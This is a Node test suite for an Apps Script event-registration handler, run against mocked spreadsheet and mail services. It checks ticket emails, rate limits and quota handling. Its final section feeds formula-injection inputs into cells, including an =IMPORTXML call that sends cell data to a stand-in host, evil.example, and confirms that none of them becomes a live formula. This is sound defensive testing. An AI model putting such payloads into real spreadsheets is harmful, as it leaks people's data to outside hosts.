/* events/registration/Code.gs run under Node against a stand-in for the sheet, the mailbox and the script's store: who gets a
   ticket by mail, what reaches a cell, and that a registration is never lost to a limit.
     node tools/event-registration-gs.test.mjs */
import fs from 'node:fs';
import vm from 'node:vm';
import { ROOT } from './paths.mjs';

let bad = 0; const chk = (l, ok, x) => { if (!ok) bad++; console.log((ok ? '  PASS  ' : '  FAIL  ') + l + (!ok && x !== undefined ? '  -> ' + JSON.stringify(x) : '')); };
const HEAD = ['Timestamp', 'Name', 'Email', 'Phone', 'Which event are you attending?', 'Ticket code', 'Ticket sent', 'Checked in'];
const EVENT = 'PDM AGM';

/* A cell as Sheets treats it: a leading apostrophe is taken off and keeps the rest as text; = + - @ at the start is a formula,
   unless the cell is pinned to text. `live` collects what became a formula. */
function sheet(name, live) {
  const cells = [], fmt = {}, at = (r, c) => (cells[r - 1] || [])[c - 1];
  const put = (r, c, v) => {
    if (typeof v === 'string' && fmt[r + ',' + c] !== '@') { if (v[0] === "'") v = v.slice(1); else if (/^[=+\-@]/.test(v)) live.push(v); }
    (cells[r - 1] ||= [])[c - 1] = v;
  };
  const sh = {
    cells, getName: () => name,
    getLastRow: () => cells.reduce((n, r, i) => (r && r.some(v => v !== undefined && v !== '') ? i + 1 : n), 0),
    getLastColumn: () => Math.max(0, ...cells.filter(Boolean).map(r => r.length)), getMaxRows: () => 1000, setFrozenRows() {}, deleteRows() {},
    appendRow(row) { const r = sh.getLastRow() + 1; row.forEach((v, i) => put(r, i + 1, v)); },
    getRange(r, c, h = 1, w = 1) {
      const each = f => { for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) f(y, x); };
      const range = {
        getValues: () => Array.from({ length: h }, (_, y) => Array.from({ length: w }, (_, x) => at(r + y, c + x) ?? '')),
        setValues(v) { each((y, x) => put(r + y, c + x, v[y][x])); return range; }, setValue(v) { put(r, c, v); return range; },
        setNumberFormat(f) { each((y, x) => { fmt[(r + y) + ',' + (c + x)] = f; }); return range; },
        clearContent() { each((y, x) => put(r + y, c + x, '')); return range; },
      };
      return range;
    },
  };
  return sh;
}
function load() {
  const live = [], mails = [], props = {}, cache = {}, state = { quota: 1500, day: '2026-12-26' }, tabs = [sheet('Form', live)];
  const book = { getSheets: () => tabs, getSheetByName: n => tabs.find(t => t.getName() === n) || null, insertSheet: n => (tabs.push(sheet(n, live)), tabs.at(-1)) };
  const g = vm.createContext({
    Date, console: { error() {}, warn() {}, log() {} },
    SpreadsheetApp: { getActiveSpreadsheet: () => book, flush() {} },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => props[k] ?? null, setProperty: (k, v) => { props[k] = v; } }) },
    CacheService: { getScriptCache: () => ({ get: k => cache[k] ?? null, put: (k, v, s) => { if (s > 21600) throw new Error('six hours at most'); cache[k] = v; } }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    MailApp: { getRemainingDailyQuota: () => state.quota, sendEmail: (to, subject, body) => { if (state.down) throw new Error('refused'); mails.push({ to, subject, body }); } },
    UrlFetchApp: { fetch: () => ({ getResponseCode: () => 500 }) },
    Utilities: { formatDate: () => state.day },
    ContentService: { MimeType: { JSON: 1 }, createTextOutput: t => ({ setMimeType: () => t }) },
  });
  vm.runInContext(fs.readFileSync(ROOT + 'events/registration/Code.gs', 'utf8'), g);
  tabs[0].appendRow(HEAD);
  const post = o => JSON.parse(g.doPost({ postData: { contents: JSON.stringify({ name: 'Test Person', email: 'a@test.invalid', phone: '012-345 6789', event: EVENT, consent: true, ...o }) } }));
  const rows = () => tabs[0].cells.slice(1).map(r => Object.fromEntries(HEAD.map((h, i) => [h, r[i]])));
  return { g, live, mails, props, cache, state, tabs, post, rows };
}

console.log('a registration for an event on the page');
{
  const page = fs.readFileSync(ROOT + 'events/index.html', 'utf8'), names = [...page.matchAll(/show:"TRUE",event:"([^"]+)"/g)].map(m => m[1]);
  const T = load();
  chk('every event baked into the page is on the list', names.length >= 5 && names.every(n => T.g.allowedEvents().includes(n)), names);
  const r = T.post({});
  chk('row, code and one mail', r.ok && r.mailed === true && /^FCR-/.test(r.code) && T.mails.length === 1 && T.rows()[0]['Ticket code'] === r.code, r);
  chk('the phone keeps its form', T.rows()[0].Phone === '012-345 6789');
  const again = T.post({});
  chk('the same again: no second row, no second mail, no code in the answer', again.duplicate && !again.resent && !again.code && T.rows().length === 1 && T.mails.length === 1, again);
  T.tabs[0].cells[1][6] = new Date(Date.now() - 11 * 60000);
  chk('after ten minutes it is sent again', T.post({}).resent === true && T.mails.length === 2);
}

console.log('\nan event the script does not know');
{
  const T = load(), r = T.post({ event: 'You won! Pay at evil.example' });
  chk('is saved, and its code shown', r.ok && r.mailed === false && !!r.code && T.rows().length === 1, r);
  chk('but nothing is mailed, now or on a second try', T.mails.length === 0 && T.post({ event: 'You won! Pay at evil.example' }).resent === false && T.mails.length === 0);
  chk('the sheet says why', /^NOT SENT: event not in ALLOWED_EVENTS/.test(T.rows()[0]['Ticket sent']));
  T.props.ALLOWED_EVENTS = 'New Talk | Another One';
  chk('the script property adds one without a deployment', T.post({ event: 'Another One', email: 'b@test.invalid' }).mailed === true && T.mails.length === 1);
}

console.log('\nwhat a flood can cost');
{
  const T = load(), events = T.g.allowedEvents(); T.props.ALLOWED_EVENTS = 'Six|Seven';
  const sent = [...events, 'Six', 'Seven'].map(event => T.post({ event }).mailed);
  chk('five an hour to one address, the rest are saved', sent.filter(Boolean).length === 5 && T.rows().length === 7 && T.mails.length === 5, sent);
  T.props.MAIL_TODAY = '2026-12-26 299';
  chk('the 300th of the day goes', T.post({ email: 'c@test.invalid' }).mailed === true);
  const over = T.post({ email: 'd@test.invalid' });
  chk('the 301st is saved with its code and not mailed', over.ok && over.mailed === false && !!over.code, over);
  T.state.day = '2026-12-27';
  chk('the next day starts again', T.post({ email: 'e@test.invalid' }).mailed === true && T.props.MAIL_TODAY === '2026-12-27 1');
  T.state.quota = 20;
  chk('the last of the mailbox quota is left alone', T.post({ email: 'f@test.invalid' }).mailed === false);
  T.state.quota = 1500; T.state.down = true;
  const f = T.post({ email: 'g@test.invalid' });
  chk('a mail Google refuses: the row and the code stay', f.ok && f.mailed === false && /^EMAIL FAILED/.test(T.rows().at(-1)['Ticket sent']), f);
}

console.log('\nwhat reaches a cell');
{
  const T = load(), evil = '=IMPORTXML("https://evil.example/?"&B2,"//a")';
  T.post({ name: '=HYPERLINK("x","y")', email: '=cmd@test.invalid', event: evil, phone: '+60 12-345 6789' });
  T.post({ name: '', email: evil + '@test.invalid', event: evil });
  T.post({ email: 'bad', event: evil }); T.post({ consent: false, email: '+x@test.invalid', event: '@SUM(1)' });
  chk('no name, address, phone or event becomes a formula, in the rows or in the log', T.live.length === 0, T.live);
  chk('and they read as they were typed', T.rows()[0].Name === '=HYPERLINK("x","y")' && T.rows()[0].Phone === '+60 12-345 6789', T.rows()[0]);
  T.g.compactRows();
  chk('nor when the rows are moved', T.live.length === 0 && T.rows()[0].Phone === '+60 12-345 6789', T.live);
  const n = T.rows().length;
  chk('a web address as a name, a very long event and an empty one are refused', !T.post({ name: 'See https://evil.example' }).ok && !T.post({ event: 'x'.repeat(121) }).ok && !T.post({ event: '' }).ok && T.rows().length === n);
}

console.log(bad ? `\n${bad} FAILED` : '\nall passed');
process.exit(bad ? 1 : 0);
